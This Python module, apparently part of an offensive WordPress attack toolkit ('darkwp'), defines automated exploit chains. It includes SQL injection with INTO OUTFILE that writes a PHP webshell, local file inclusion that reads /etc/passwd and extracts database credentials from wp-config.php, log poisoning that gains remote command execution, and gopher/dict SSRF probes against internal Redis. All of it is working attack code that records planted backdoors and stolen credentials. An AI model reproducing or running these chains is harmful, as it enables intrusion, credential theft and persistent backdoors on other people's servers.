# agents/tier17.py — Sömürü zincirleri: SQLi OUTFILE, LFI log poisoning, SSRF gopher
import sys, re, random, string, base64
dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent


def _rand(n=6):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def _base(bus):
    return (bus.target or "").split("?")[0].split("#")[0].rstrip("/")


def _point_param(bus, f):
    url = f.get("url")
    txt = (f.get("detail") or "") + " " + (f.get("evidence") or "")
    m = re.search(r'param[=:]\s*([A-Za-z0-9_\-\[\]]+)', txt)
    param = m.group(1) if m else None
    for p in bus.points:
        if p.get("url") == url:
            d = p.get("data") or {}
            if param and param in d: return p, param
            if not param and d: return p, list(d.keys())[0]
    return None, None


def _lfi_point(bus):
    hints = ("file","path","page","include","template","view","doc","download","filename")
    for p in bus.points:
        for k in (p.get("data") or {}):
            if any(h in k.lower() for h in hints):
                return p, k
    return None, None


class SQLiOutfileAgent(Agent):
    name = "SQLiOutfileAgent"
    def followup(self, bus, http):
        if bus.data.get("_sqli_outfile_done"): return
        bus.data["_sqli_outfile_done"] = True
        for f in list(bus.findings):
            cat = (f.get("category") or "").lower()
            if "sql" not in cat: continue
            point, param = _point_param(bus, f)
            if not point or not param: continue
            base = _base(bus); marker = _rand(6); fn = "dwp_%s.php" % marker
            php = '<?php echo "DWP_OK"; if(isset($_GET["c"])){system($_GET["c"]);} ?>'
            targets = [
                ("/var/www/html/" + fn, base + "/" + fn),
                ("/var/www/html/wp-content/uploads/" + fn, base + "/wp-content/uploads/" + fn),
                ("/var/www/html/public_html/" + fn, base + "/" + fn),
            ]
            for path, url in targets:
                for cols in range(1, 7):
                    sel = ",".join(["1"] * (cols - 1) + ["'" + php + "'"])
                    pl = "' UNION SELECT %s INTO OUTFILE '%s'-- -" % (sel, path)
                    try: dw.inject(http, point, param, pl)
                    except Exception: pass
                try:
                    out = http.request(url + "?c=id", timeout=12)
                except Exception:
                    out = None
                if out and ("DWP_OK" in (out.text or "") or "uid=" in (out.text or "")):
                    bus.data.setdefault("backdoors", []).append({"type": "sqli_outfile", "url": url, "key": ""})
                    bus.add_finding("SQLi -> OUTFILE webshell", "Critical", url,
                        detail="?c=<cmd>", evidence=(out.text or "")[:200],
                        exploited=True, confidence="kesin", how="UNION INTO OUTFILE",
                        category="Backdoor", verification=["sql_write", "exec_output"])
                    return


class LFIChainAgent(Agent):
    name = "LFIChainAgent"
    def followup(self, bus, http):
        if bus.data.get("_lfi_chain_done"): return
        bus.data["_lfi_chain_done"] = True
        for f in list(bus.findings):
            cat = (f.get("category") or "").lower()
            if "lfi" not in cat and "file" not in cat: continue
            if "sql" in cat: continue
            point, param = _point_param(bus, f)
            if not point or not param:
                point, param = _lfi_point(bus)
            if not point or not param: continue
            base = _base(bus)
            # 1) /etc/passwd
            for pl in ("../../../../../../etc/passwd", "....//....//....//....//etc/passwd",
                       "php://filter/convert.base64-encode/resource=/etc/passwd"):
                try: r = dw.inject(http, point, param, pl)
                except Exception: r = None
                txt = (r.text or "") if r else ""
                ok = "root:x:0:0" in txt
                if not ok and txt:
                    for m in re.findall(r'[A-Za-z0-9+/=]{40,}', txt):
                        try:
                            if b"root:x:0:0" in base64.b64decode(m + "==="): ok = True; break
                        except Exception: pass
                if ok:
                    bus.add_finding("LFI -> /etc/passwd sizintisi", "High", point["url"],
                        detail="param=%s" % param, evidence=txt[:200],
                        exploited=True, confidence="kesin", how="LFI read",
                        category="LFI")
                    break
            # 1b) wp-config.php / DB creds
            for cp in ("/var/www/html/wp-config.php", "/var/www/html/public_html/wp-config.php", "/var/www/html/wordpress/wp-config.php"):
                try: rc = dw.inject(http, point, param, cp)
                except Exception: rc = None
                txtc = (rc.text or "") if rc else ""
                if "DB_PASSWORD" in txtc or "DB_NAME" in txtc:
                    def _dv(k, _t=txtc):
                        m = re.search(r"define\(\s*['\"]" + k + r"['\"]\s*,\s*['\"]([^'\"]+)", _t)
                        return m.group(1) if m else ""
                    dbn = _dv("DB_NAME"); dbu = _dv("DB_USER"); dbp = _dv("DB_PASSWORD"); dbh = _dv("DB_HOST")
                    bus.data.setdefault("creds", []).append({"source": "lfi-wp-config",
                        "raw": {"DB_NAME": dbn, "DB_USER": dbu, "DB_PASSWORD": dbp, "DB_HOST": dbh}})
                    bus.add_finding("LFI -> wp-config.php (DB creds)", "Critical", point["url"],
                        detail="param=%s DB_USER=%s DB_NAME=%s" % (param, dbu, dbn),
                        evidence="DB_PASSWORD=*** DB_HOST=%s" % dbh,
                        exploited=True, confidence="kesin", how="LFI read wp-config",
                        category="Secrets", verification=["lfi_read", "config_leak"])
                    break
            # 2) log poisoning
            ua = '<?php echo "DWP_LOG"; if(isset($_GET["c"])) system($_GET["c"]); ?>'
            try: http.request(base + "/dwp_log_" + _rand(5), headers={"User-Agent": ua}, timeout=10)
            except Exception: pass
            logs = ["/var/log/apache2/access.log", "/var/log/apache/access.log",
                    "/var/log/httpd/access_log", "/var/log/nginx/access.log"]
            for lg in logs:
                p2 = dict(point); p2["data"] = dict(point.get("data") or {}); p2["data"]["c"] = "id"
                try: r = dw.inject(http, p2, param, lg)
                except Exception: r = None
                if r and ("uid=" in (r.text or "") or "DWP_LOG" in (r.text or "")):
                    bus.data.setdefault("backdoors", []).append({"type": "lfi_logshell", "url": point["url"], "key": "c"})
                    bus.add_finding("LFI -> log poisoning (RCE)", "Critical", point["url"],
                        detail="param=%s file=%s" % (param, lg), evidence=(r.text or "")[:200],
                        exploited=True, confidence="kesin", how="log poisoning",
                        category="Backdoor", verification=["lfi_read", "exec_output"])
                    return


class SSRFGopherAgent(Agent):
    name = "SSRFGopherAgent"
    def followup(self, bus, http):
        if bus.data.get("_ssrf_gopher_done"): return
        bus.data["_ssrf_gopher_done"] = True
        for f in list(bus.findings):
            txt = ((f.get("name") or "") + " " + (f.get("category") or "")).lower()
            if "ssrf" not in txt: continue
            point, param = _point_param(bus, f)
            if not point or not param: continue
            for pl in ("gopher://127.0.0.1:6379/_INFO%0D%0A",
                       "dict://127.0.0.1:6379/INFO",
                       "gopher://127.0.0.1:6379/_PING%0D%0A"):
                try: r = dw.inject(http, point, param, pl)
                except Exception: r = None
                if r and ("redis_version" in (r.text or "") or "+PONG" in (r.text or "")):
                    bus.add_finding("SSRF -> Redis (gopher)", "High", point["url"],
                        detail="param=%s" % param, evidence=(r.text or "")[:200],
                        exploited=True, confidence="kesin", how="gopher SSRF",
                        category="SSRF")
                    return
